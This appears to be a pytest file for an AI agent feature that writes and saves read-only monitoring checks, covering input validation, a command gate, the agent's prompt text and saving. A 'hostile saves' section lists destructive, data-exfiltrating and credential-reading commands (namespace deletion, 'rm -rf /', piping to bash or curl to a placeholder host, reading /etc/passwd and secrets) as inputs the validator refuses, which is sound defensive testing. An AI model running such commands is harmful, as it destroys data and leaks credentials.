"""A monitor's checks: the writer that writes them, and the tool it saves them with (DEV-1880, step 1)."""
import json
from contextlib import contextmanager
from types import SimpleNamespace
from unittest.mock import MagicMock

import pytest

from services.actions import monitor_checks, monitor_parts
from services.actions.monitor_study import study_title
from services.detection import STATUS_ERROR, STATUS_FAIL, STATUS_PASS
from services.detection.assertion import Verdict


@pytest.fixture(autouse=True)
def monitors_are_actions(monkeypatch):
    monkeypatch.setenv("MONITORING_VERSION", "actions")
    monkeypatch.delenv("MONITOR_CHECKS_ENABLED", raising=False)


def _check(**changed):
    check = {
        "name": "orders-worker-replicas", "provider": "onprem_kubectl", "target": "cluster-1",
        "command": "get deployment orders-worker -n shop -o jsonpath={.status.readyReplicas}",
        "expect": "number", "op": "gte", "value": 1, "window_seconds": 0,
    }
    check.update(changed)
    return check


# --- the switch ----------------------------------------------------------------------------------

def test_checks_are_on_by_default_and_off_with_their_own_switch(monkeypatch):
    assert monitor_checks.enabled()
    monkeypatch.setenv("MONITOR_CHECKS_ENABLED", "false")
    assert not monitor_checks.enabled()


@pytest.mark.parametrize("value, count", [(None, 25), ("40", 40), ("0", 1), ("900", 50), ("many", 25)])
def test_an_install_may_set_how_many_checks_a_monitor_has_within_what_a_heartbeat_can_run(monkeypatch, value, count):
    monkeypatch.delenv("MONITOR_CHECKS_MAX", raising=False)
    if value is not None:
        monkeypatch.setenv("MONITOR_CHECKS_MAX", value)
    assert monitor_checks._env_count("MONITOR_CHECKS_MAX", 25, 50) == count


def test_the_legacy_checks_switch_does_not_turn_them_off(monkeypatch):
    monkeypatch.setenv("DETECTION_CHECKS_ENABLED", "false")
    assert monitor_checks.enabled()


def test_they_are_off_where_monitors_are_not_actions(monkeypatch):
    monkeypatch.setenv("MONITORING_VERSION", "legacy")
    assert not monitor_checks.enabled()


def test_the_mark_is_the_one_the_monitors_study_is_saved_under():
    action = {"id": "a1", "instructions": "Check for security failures"}
    assert study_title(action).endswith(" " + monitor_checks.study_mark(action))
    assert len(monitor_checks.study_mark(action)) == 8


# --- what the writer may save --------------------------------------------------------------------

def test_a_read_on_a_laptop_can_be_a_check():
    check, problem = monitor_checks.clean_command(
        _check(provider="laptop", target="", command="kubectl get pods -n shop -o name"))
    assert problem == ""
    assert (check["provider"], check["command"]) == ("laptop", "kubectl get pods -n shop -o name")


def test_a_read_with_a_healthy_answer_is_kept():
    check, problem = monitor_checks.clean_command(_check())
    assert problem == ""
    assert check == {
        "name": "orders-worker-replicas", "provider": "onprem_kubectl", "target": "cluster-1",
        "command": _check()["command"], "window_seconds": 0,
        "assertion": {"expect": "number", "op": "gte", "value": 1},
    }


@pytest.mark.parametrize("changed, said", [
    ({"command": "delete deployment orders-worker -n shop"}, "not read-only"),
    ({"command": "get pods -n shop -w"}, "answer once"),
    # A laptop takes a whole command with no shell, and only its own read-only ones.
    ({"provider": "laptop", "command": "kubectl get pods -n shop | wc -l"}, "runs with no shell"),
    ({"provider": "laptop", "command": "kubectl delete pod web -n shop"}, "not read-only"),
    ({"target": ""}, "cluster_id"),
    ({"op": "about"}, "op for a number"),
    ({"name": ""}, "name"),
    # A span shorter than the time between heartbeats would leave time unread.
    ({"command": "logs -n shop deploy/orders --since-time={from} | grep -c ERROR", "window_seconds": 300},
     "shorter than interval_seconds"),
    ({"command": "logs -n shop deploy/orders --since-time={from} | grep -c ERROR"}, "window_seconds is required"),
])
def test_a_check_that_could_never_be_right_is_refused_before_it_runs(changed, said):
    check, problem = monitor_checks.clean_command(_check(**changed))
    assert check is None
    assert said in problem


def test_a_check_may_read_a_span_of_time_at_least_as_long_as_a_heartbeat():
    check, problem = monitor_checks.clean_command(_check(
        command="logs -n shop deploy/orders --since-time={from} | grep -c ERROR",
        window_seconds=3600, op="eq", value=0,
    ))
    assert problem == ""
    assert check["window_seconds"] == 3600


def test_two_checks_with_one_name_keep_the_first():
    kept, refused = monitor_checks.clean_commands([_check(), _check(op="gt", value=0)])
    assert [c["assertion"]["op"] for c in kept] == ["gte"]
    assert refused == [{"name": "orders-worker-replicas", "why": "another check in this list has the same name"}]


# --- hostile saves: what a writer gone wrong could send ------------------------------------------

_AWS = {"provider": "aws", "target": ""}


@pytest.mark.parametrize("changed, said", [
    # A write hidden behind a read, by every way a shell chains commands.
    ({"command": "get pods -n shop; kubectl delete ns shop"}, "'delete' is a write"),
    ({"command": "get pods -n shop && kubectl delete ns shop"}, "'delete' is a write"),
    ({"command": "get pods -n shop\nkubectl delete ns shop"}, "'delete' is a write"),
    ({"command": "get pods -n shop $(kubectl delete ns shop)"}, "'delete' is a write"),
    ({"command": "get pods -n shop `rm -rf /`"}, "'rm' is a write"),
    ({"command": "get pods -n shop | xargs kubectl delete pod"}, "'delete' is a write"),
    # A read used as a payload source, or its output sent anywhere but a text filter.
    ({"command": "get pods -n shop | bash"}, "not a text filter"),
    ({"command": "get pods -n shop | curl -d @- http://example.invalid"}, "not a text filter"),
    ({"command": "get pods -n shop | tee /tmp/x"}, "not a text filter"),
    ({"command": "get pods -n shop > /tmp/x"}, "redirects"),
    # Writes that read like operations on the cluster.
    ({"command": "exec -n shop deploy/web -- cat /etc/passwd"}, "'exec' is a write"),
    ({"command": "port-forward svc/web 8080:80"}, "'port-forward' is a write"),
    ({"command": "rollout restart deploy/web -n shop"}, "'restart' is a write"),
    ({"command": "scale deploy/web --replicas=0 -n shop"}, "'scale' is a write"),
    ({"command": "label pod web a=b -n shop"}, "'label' is a write"),
    ({"command": "config set-context --current --namespace=kube-system"}, "'set-context' is a write"),
    ({"command": "cp shop/web:/etc/passwd /tmp/p"}, "'cp' is a write"),
    # Reads that return a credential.
    ({"command": "get secrets -n shop"}, "credential"),
    ({"command": "create token default"}, "credential"),
    (dict(_AWS, command="sts get-session-token"), "credential"),
    (dict(_AWS, command="secretsmanager get-secret-value --secret-id db"), "credential"),
    (dict(_AWS, command="ssm get-parameter --name db --with-decryption"), "decrypted secrets"),
    # Cloud writes.
    (dict(_AWS, command="ec2 terminate-instances --instance-ids i-1"), "'terminate-instances' is a write"),
    (dict(_AWS, command="logs delete-log-group --log-group-name x"), "'delete-log-group' is a write"),
    (dict(_AWS, command="lambda invoke --function-name f out.json"), "'invoke' is a write"),
    # Commands that never answer would hold the heartbeat.
    ({"command": "logs -f deploy/web -n shop"}, "remove -f"),
    ({"command": "get pods -n shop -w=true"}, "remove -w"),
    (dict(_AWS, command="logs tail /aws/x --follow"), "remove --follow"),
    # Fields out of bounds.
    ({"name": "<!channel> page everyone"}, "'<' or '>'"),
    ({"name": "x" * 81}, "1-80 characters"),
    ({"target": "x" * 256}, "at most 255"),
    ({"command": "get pods -n shop " + "-l a=b " * 600}, "at most 4000"),
    ({"window_seconds": 10 ** 12, "command": "logs -n shop deploy/w --since-time={from} | grep -c E"},
     "window_seconds must be between"),
    ({"expect": "regex"}, "expect must be"),
    ({"op": ["gte"]}, "op must be a string"),
    ({"value": "lots"}, "finite number"),
    ({"value": float("nan")}, "finite number"),
])
def test_a_hostile_check_is_refused_before_anything_runs(changed, said):
    check, problem = monitor_checks.clean_command(_check(**changed))
    assert check is None
    assert said in problem


def test_a_list_with_hostile_checks_in_it_saves_only_the_others_and_runs_nothing_hostile(tool):
    answer = _save(tool, [
        _check(name="ok"),
        _check(name="chained", command="get pods -n shop; kubectl delete ns shop"),
        _check(name="piped", command="get pods -n shop | bash"),
        "not a check",
        None,
    ])
    assert answer["saved"] == 1
    assert {r["name"] for r in answer["refused"]} == {"chained", "piped", "(no name)"}
    assert [name for name, *_ in tool.judged] == ["ok"]
    assert tool.saved == [("a1", "abcd1234", ["ok"])]


@pytest.mark.parametrize("field, value", [
    # Lax parsing would read these as numbers.
    ("value", False), ("value", True), ("value", [1]), ("value", {"a": 1}),
    ("window_seconds", "3600"), ("window_seconds", 3600.0), ("window_seconds", True),
])
def test_the_tools_arguments_refuse_a_value_of_the_wrong_type(field, value):
    from pydantic import ValidationError
    from chat.backend.agent.tools.monitor_checks_tool import SaveMonitorChecksArgs

    checks = [_check(**{field: value})]
    with pytest.raises(ValidationError):
        SaveMonitorChecksArgs(checks=checks)


def test_the_save_tool_of_a_hand_made_monitor_asks_for_exactly_what_it_always_did():
    import hashlib
    from chat.backend.agent.tools.monitor_checks_tool import MonitorCheck, SaveMonitorChecksArgs

    assert {name: field.description for name, field in SaveMonitorChecksArgs.model_fields.items()} == {
        "checks": "The full list, at most 25. It replaces the list saved before."}
    told = "\n".join("%s %s: %s" % (name, field.is_required(), field.description)
                     for name, field in MonitorCheck.model_fields.items())
    assert hashlib.sha256(told.encode()).hexdigest() == "fb6cfb0fcd50860abdf47020ba67c3840e0a5ff8b8e88447c6ebc36aab04307a"


def test_the_gate_judges_the_command_as_it_will_run(monkeypatch):
    from chat.backend.agent.tools import monitor_checks_tool as tool
    import utils.auth.command_gate as command_gate

    seen = []
    monkeypatch.setattr(command_gate, "gate_command", lambda **kw: seen.append(kw) or SimpleNamespace(
        allowed=False, block_reason="matches deny rule"))
    check, _ = monitor_checks.clean_command(_check(
        command="logs -n shop deploy/orders --since-time={from} | grep -c ERROR", window_seconds=3600,
        op="eq", value=0))
    assert tool._gate_refusal("u1", check) == "matches deny rule"
    assert seen[0]["tool_name"] == "save_monitor_checks"
    command = seen[0]["command"]
    assert command.startswith("kubectl logs -n shop deploy/orders --since-time=")
    assert "{from}" not in command


# --- the writer's prompt -------------------------------------------------------------------------

# The spec's text, word for word (DEV-1880, "The writer's prompt"). Not reworded without Noah.
_SPEC_PROMPT = """Check for security failures or security breaches.

----- study -----
STUDY TEXT
----- end of study -----

Aurora studied this monitor when it was set up. The study is between the lines above.
Write the commands Aurora will run by itself every 15 minutes, with no model, between the monitor's runs.
They are the heartbeat of what the person asked about: when one of them is off, the monitor is run to look.

Choose them across everything connected that bears on the person's sentence, not one system only:
- Each is one read-only command that answers once and exits, with its output shaped to one
  number or a short text, and the answer it gives while healthy.
- Aim them at the ways this would fail that the study lists, the quiet ones included.
  A failure that has already happened once is the first thing to have a command for.
- A command reads whether the thing is working, not what shape it has today. One that would go
  off on a normal deploy, restart or scale-up is a bad command.
- Each way of failing gets a command that reads the thing itself, not only a sign that something
  changed. What cannot be read that way, leave out.
- The study's own checks are where to start. Use only commands you ran yourself in this run and saw work.
- Ten to fifteen is typical. Fewer is right when fewer cover it.

Save them with save_monitor_checks. It runs every command once. One that cannot run is refused.
One that is off right now is reported back: correct its healthy answer, unless what it shows is a
real problem. Calling it again replaces the whole list, so send the full corrected list.
Change nothing, open no incident and give no new verdict: the one above stands."""


def test_the_writer_is_given_the_specs_prompt_word_for_word_and_told_a_check_may_call_a_tool():
    prompt = monitor_checks.writer_prompt(" Check for security failures or security breaches.\n", "STUDY TEXT\n")
    # It is a step of the monitor's own run, after its verdict: one line says so, and the verdict
    # reader takes nothing from that line on.
    lead = "One more step, now that your verdict above is given and recorded.\nIt is about what the person asked you to watch:\n\n"
    assert prompt.startswith(lead + _SPEC_PROMPT + "\n\n")
    assert prompt[len(lead) + len(_SPEC_PROMPT):] == (
        "\n\nA command can also be one call of a read tool you used in this run (Datadog, New Relic, Elastic,"
        "\nRabbitMQ, an incident platform, ...): give its tool, args and a path to the one value it reads.")


# --- a check that calls a read tool --------------------------------------------------------------

def _tool_check(**changed):
    check = {"name": "live-incidents", "tool": "list_incidentio_incidents", "args": {"status": "live"},
             "path": "length(incidents)", "expect": "number", "op": "eq", "value": 0}
    check.update(changed)
    return check


def test_a_tool_check_is_kept_with_its_tool_args_and_path():
    check, problem = monitor_checks.clean_command(_tool_check())
    assert problem == ""
    assert check == {"name": "live-incidents", "tool": "list_incidentio_incidents", "args": {"status": "live"},
                     "path": "length(incidents)", "assertion": {"expect": "number", "op": "eq", "value": 0}}
    assert monitor_checks.describe(check) == 'list_incidentio_incidents {"status": "live"} | path length(incidents)'
    assert monitor_checks.describe(_check()) == _check()["command"]


@pytest.mark.parametrize("changed, said", [
    ({"command": "get pods"}, "a check has a command or a tool, not both"),
    ({"window_seconds": 900}, "window_seconds is for a command"),
    ({"tool": "jira_add_comment"}, "jira_add_comment cannot be a check"),
    ({"args": {"user_id": "u2"}}, "args must not set user_id"),
    ({"path": "incidents["}, "path is not a JMESPath expression"),
    ({"op": "contains"}, "op for a number must be one of"),
])
def test_a_tool_check_that_writes_or_could_never_be_read_is_refused_before_it_runs(changed, said):
    check, problem = monitor_checks.clean_command(_tool_check(**changed))
    assert check is None
    assert problem.startswith(said)


# --- starting the writer -------------------------------------------------------------------------

_ACTION = {"id": "a1", "name": "Security", "instructions": "Check for security failures",
           "trigger_config": {"monitor": True}, "enabled": True, "owner": "u1"}


@pytest.fixture
def rig(monkeypatch):
    cur = MagicMock()
    conn = MagicMock()

    @contextmanager
    def org_cursor(user_id, what):
        yield cur, conn, "org-1"

    monkeypatch.setattr(monitor_checks, "_org_cursor", org_cursor)
    rig = SimpleNamespace(cur=cur, conn=conn, action=dict(_ACTION), study="STUDY", claimed=True, system=None)
    monkeypatch.setattr(monitor_checks, "load_action", lambda c, org_id, action_id, lock=False: rig.action)
    monkeypatch.setattr(monitor_checks, "saved_study", lambda user_id, action: rig.study)
    monkeypatch.setattr(monitor_checks, "_claim", lambda c, org_id, action_id, mark: rig.claimed)
    monkeypatch.setattr(monitor_parts, "system_of", lambda user_id, action_id: rig.system)
    return rig


def test_a_studied_monitor_with_no_checks_is_given_the_step_that_writes_them(rig):
    prompt, meta = monitor_checks.after_monitor_run("u1", "a1")
    assert meta == {"source": "monitor_checks", "action_id": "a1", "study_mark": monitor_checks.study_mark(_ACTION)}
    assert prompt == monitor_checks.writer_prompt("Check for security failures", "STUDY")
    rig.conn.commit.assert_called()


_SYSTEM_STUDY = "## System\nA shop.\n## Front door\nPeople can pay.\n## Part: orders database\nPostgres."


def test_a_hand_made_monitor_is_given_its_own_step_even_when_its_study_has_such_headings(rig):
    rig.study = _SYSTEM_STUDY
    prompt, meta = monitor_checks.after_monitor_run("u1", "a1")
    assert "system" not in meta
    assert prompt == monitor_checks.writer_prompt("Check for security failures", _SYSTEM_STUDY)


def test_a_system_s_step_saves_each_part(rig, monkeypatch):
    rig.study, rig.system = _SYSTEM_STUDY, {"account": "", "why": "", "parts": []}
    prompt, meta = monitor_checks.after_monitor_run("u1", "a1")
    assert meta["system"] is True
    assert prompt.startswith(monitor_checks.CHECKS_STEP)
    assert "\n- orders database\n" in prompt
    # A study with no parts, or automatic monitors switched off: the step of any monitor.
    monkeypatch.setenv("AUTO_MONITORS_ENABLED", "false")
    assert "system" not in monitor_checks.after_monitor_run("u1", "a1")[1]
    monkeypatch.delenv("AUTO_MONITORS_ENABLED")
    rig.study = "STUDY"
    assert "system" not in monitor_checks.after_monitor_run("u1", "a1")[1]


@pytest.mark.parametrize("what", ["not a monitor", "paused during its run", "run by someone else", "not studied",
                                  "already has checks or a writer", "switched off",
                                  "runs as often as its checks would", "its org has no room"])
def test_no_step_is_given_when_there_is_nothing_to_write(rig, monkeypatch, what):
    if what == "paused during its run":
        rig.action["enabled"] = False
    elif what == "run by someone else":
        # Its checks run as its owner, so the checks are written in its owner's run.
        rig.action["owner"] = "u2"
    elif what == "not a monitor":
        rig.action["trigger_config"] = {"interval_seconds": 3600}
    elif what == "not studied":
        rig.study = None
    elif what == "runs as often as its checks would":
        rig.action["trigger_config"] = {"monitor": True, "interval_seconds": 900}
    elif what == "its org has no room":
        monkeypatch.setattr(monitor_checks, "_org_room", lambda cur, org_id, action_id: 0)
    elif what == "already has checks or a writer":
        rig.claimed = False
    else:
        monkeypatch.setenv("MONITOR_CHECKS_ENABLED", "false")
    assert monitor_checks.after_monitor_run("u1", "a1") is None


def test_a_failure_to_give_the_step_never_reaches_the_monitor_run(rig, monkeypatch):
    monkeypatch.setattr(monitor_checks, "_claim", MagicMock(side_effect=RuntimeError("database down")))
    assert monitor_checks.after_monitor_run("u1", "a1") is None


def test_the_claim_takes_a_row_only_for_a_new_study_or_a_writer_gone_quiet():
    sql = monitor_checks._CLAIM_SQL
    assert "monitor_checks.study_mark <> EXCLUDED.study_mark" in sql
    assert "monitor_checks.state = 'writing'" in sql
    assert "monitor_checks.tries < %s" in sql
    cur = MagicMock()
    cur.fetchone.return_value = None
    assert monitor_checks._claim(cur, "org-1", "a1", "abcd1234") is False
    assert cur.execute.call_args.args[1] == ("a1", "org-1", "abcd1234", 60, monitor_checks.MAX_TRIES)


# --- the tool ------------------------------------------------------------------------------------

@pytest.fixture
def tool(monkeypatch):
    from chat.backend.agent.tools import monitor_checks_tool as tool
    from services.detection import execution

    t = SimpleNamespace(module=tool, verdicts={}, judged=[], released=[], saved=[], gate={})
    monkeypatch.setattr(tool, "_writer_run", lambda: ("a1", "abcd1234"))
    monkeypatch.setattr(tool, "_gate_refusal", lambda user_id, check: t.gate.get(check["name"], ""))

    def judge(check, user_id, check_id, at=None, timeout=None, keep_pod=False):
        t.judged.append((check["name"], check_id, timeout, keep_pod))
        return t.verdicts.get(check["name"], Verdict(STATUS_PASS, observed="2"))

    monkeypatch.setattr(execution, "judge", judge)
    monkeypatch.setattr(execution, "release_pod", lambda user_id, check_id: t.released.append(check_id))

    def save(user_id, action_id, mark, checks):
        t.saved.append((action_id, mark, [c["name"] for c in checks]))
        return True

    monkeypatch.setattr(monitor_checks, "save", save)
    return t


def _save(tool, checks):
    return json.loads(tool.module.save_monitor_checks(checks=checks, user_id="u1"))


def test_every_check_runs_once_in_one_pod_and_the_ones_that_ran_are_saved(tool):
    answer = _save(tool, [_check(name="a"), _check(name="b")])
    assert answer == {"saved": 2}
    assert tool.judged == [("a", "monitor-a1", 15, True), ("b", "monitor-a1", 15, True)]
    assert tool.released == ["monitor-a1"]
    assert tool.saved == [("a1", "abcd1234", ["a", "b"])]


def test_one_that_cannot_run_is_refused_and_one_that_is_off_is_saved_and_reported(tool):
    tool.verdicts = {
        "a": Verdict(STATUS_ERROR, detail="NotFound", ran=True),
        "b": Verdict(STATUS_FAIL, observed="0", detail="0 gte 1 is false"),
    }
    answer = _save(tool, [_check(name="a"), _check(name="b"), _check(name="c")])
    assert answer["saved"] == 2
    assert answer["refused"] == [{"name": "a", "why": "could not run: NotFound"}]
    assert answer["off_now"] == [{"name": "b", "answer": "0", "detail": "0 gte 1 is false"}]
    assert tool.saved == [("a1", "abcd1234", ["b", "c"])]


def test_a_check_the_command_gate_refuses_is_never_run(tool):
    tool.gate = {"a": "blocked by org policy"}
    answer = _save(tool, [_check(name="a"), _check(name="b")])
    assert answer["refused"] == [{"name": "a", "why": "blocked by org policy"}]
    assert [name for name, *_ in tool.judged] == ["b"]


def test_a_tool_check_runs_no_command_so_the_command_gate_is_not_asked(tool):
    tool.gate = {"live-incidents": "would be refused as a command"}
    answer = _save(tool, [_tool_check(), _check(name="b")])
    assert answer == {"saved": 2}
    assert [name for name, *_ in tool.judged] == ["live-incidents", "b"]


def test_nothing_is_saved_when_no_check_could_run(tool):
    tool.verdicts = {"a": Verdict(STATUS_ERROR, detail="denied", ran=False)}
    answer = _save(tool, [_check(name="a"), _check(name="b", command="delete pod web")])
    assert answer["error"] == "None of these checks could be saved."
    assert len(answer["refused"]) == 2
    assert tool.saved == []


def test_at_most_25_checks(tool):
    answer = _save(tool, [_check(name="c%d" % i) for i in range(26)])
    assert "At most 25" in answer["error"]
    assert tool.judged == []


def test_only_the_writers_own_run_can_save(tool, monkeypatch):
    monkeypatch.setattr(tool.module, "_writer_run", lambda: None)
    assert "Only the run Aurora starts" in _save(tool, [_check()])["error"]
    assert tool.judged == []


def test_nothing_runs_when_checks_are_switched_off(tool, monkeypatch):
    monkeypatch.setenv("MONITOR_CHECKS_ENABLED", "false")
    assert "turned off" in _save(tool, [_check()])["error"]
    assert tool.judged == []


def test_checks_for_a_sentence_that_changed_meanwhile_are_not_saved(tool, monkeypatch):
    monkeypatch.setattr(monitor_checks, "save", lambda *args: False)
    assert "nothing was saved" in _save(tool, [_check()])["error"]


@pytest.mark.parametrize("room, said", [(0, "Stop: this monitor runs on its schedule"),
                                         (3, "has room for 3. Send only the 3")])
def test_checks_past_the_orgs_cap_are_not_saved_and_the_writer_is_told_how_many_fit(tool, monkeypatch, room, said):
    def save(*_args):
        raise monitor_checks.OrgFull(room)

    monkeypatch.setattr(monitor_checks, "save", save)
    assert said in _save(tool, [_check()])["error"]


def test_the_monitor_comes_from_the_runs_trigger_and_never_from_the_model(monkeypatch):
    from chat.backend.agent.tools import monitor_checks_tool as tool
    import utils.cloud.cloud_utils as cloud_utils

    state = SimpleNamespace(trigger_source="monitor_checks",
                            trigger_metadata={"action_id": "a1", "study_mark": "abcd1234"})
    monkeypatch.setattr(cloud_utils, "get_state_context", lambda: state)
    assert tool._writer_run() == ("a1", "abcd1234")
    state.trigger_source = "action"
    assert tool._writer_run() is None
    assert "action_id" not in tool.SaveMonitorChecksArgs.model_fields


def test_the_heartbeat_and_the_writer_run_in_different_pods():
    from services.actions import monitor_heartbeat

    assert monitor_heartbeat.beat_pod_id("a1") != monitor_checks.pod_id("a1")
